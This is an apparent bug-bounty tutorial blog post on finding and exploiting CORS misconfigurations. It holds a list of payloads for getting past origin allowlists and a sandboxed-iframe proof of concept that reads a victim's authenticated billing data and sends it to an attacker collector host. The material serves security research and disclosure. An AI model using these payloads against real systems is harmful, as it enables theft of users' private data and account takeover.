# Intigriti - CORS: complete guide to exploiting advanced CORS misconfiguration
Source: https://www.intigriti.com/researchers/blog/hacking-tools/exploiting-cors-misconfiguration-vulnerabilities
Author: blackbird-eu | 2025-05-18 (updated 2026-10-15)
Scraped: 2026-11-29 (cookie boilerplate trimmed)

## Core headers
- `Access-Control-Allow-Origin` (ACAO): which origin may read the response.
- `Access-Control-Allow-Credentials` (ACAC): MAKES OR BREAKS the attack. If `true`, the browser
  forwards credentials (cookies, client certs, `Authorization` header) on the cross-origin request,
  so you read data AS the authenticated victim. If `false`/absent, you'd have to supply creds
  yourself -> usually no realistic exploit (always get a working credentialed PoC before reporting).
- Preflight (`OPTIONS`) checks the origin before the real credentialed request for non-simple requests.
- `*` wildcard cannot combine with `ACAC: true` (often a non-exploitable indicator).
- `null`: valid ACAO value; browser sends `Origin: null` from `data:`/`file:`/sandboxed docs.

## Identifying
Send a request with a likely-trusted `Origin:` and inspect for CORS reflections. Note whether ACAC
is true. Then probe validation flaws.

## Simple exploitation (origin reflection / contains-check)
If the server reflects any origin, or validates by "does the origin CONTAIN the trusted string",
host the PoC on `trusted-origin.attacker.com`:
```
GET /api/account/billing   Origin: https://trusted-origin.attacker.com   Cookie: ...
```
Credentialed read -> high-severity sensitive info disclosure.

## Weak regex / allowlist bypass payload list
```
*                                   # non-exploitable (no creds)
null
https://attacker.com
https://example.comattacker.com
https://example.com.attacker.com    # trusted-as-subdomain-of-attacker
https://example.computer            # suffix/regex catches "example.com"
https://attacker.comexample.com
https://examplecom                  # unescaped '.' in regex
https://localhostexample.com        # if 'localhost' whitelisted
https://subdomain-takeover.example.com   # if a subdomain is takeover-able
# special chars (browser-specific; need a wildcard DNS *.attacker.com):
https://example.com%.attacker.com
https://example.com@.attacker.com
https://example.com`.attacker.com   # Safari only
```
TIP: use PortSwigger's URL validation bypass cheat sheet for harder pattern validations.

## Advanced: null origin PoC (sandboxed iframe, srcdoc)
```
<iframe sandbox="allow-scripts" srcdoc="
  <script>
    fetch('https://api.example.com/api/account/billing',{credentials:'include'})
      .then(async d => fetch('http://attacker/collector?data='+btoa(await d.text())));
  </script>">
</iframe>
```
If server returns `ACAO: null` + `ACAC: true`, the sandboxed request reads the sensitive data.
Note: a sandboxed fetch runs in an isolated origin; it still carries the VICTIM's cookies for the
target because `credentials:'include'` + the server trusting `null`. (For non-authed/internal reads
the sandbox is fine too.)

## Whitelisted third-party dev platforms
Dev platforms are sometimes (temporarily) whitelisted; test and host the PoC there:
`https://github.io`, `https://stackblitz.com`, `https://codepen.io`, `https://jsfiddle.net`.

## CORS -> SSRF (internal resources)
CORS misconfig can escalate to SSRF: craft a PoC that reads INTERNAL-only resources via the victim's
browser and exfiltrates them, without needing ACAC (network location is the trust). Cross-ref ssrf.

## Impact
Sensitive info disclosure (PII, API keys, CSRF tokens) up to account takeover; SSRF into internal
hosts. An underestimated, high-impact client-side class.
```
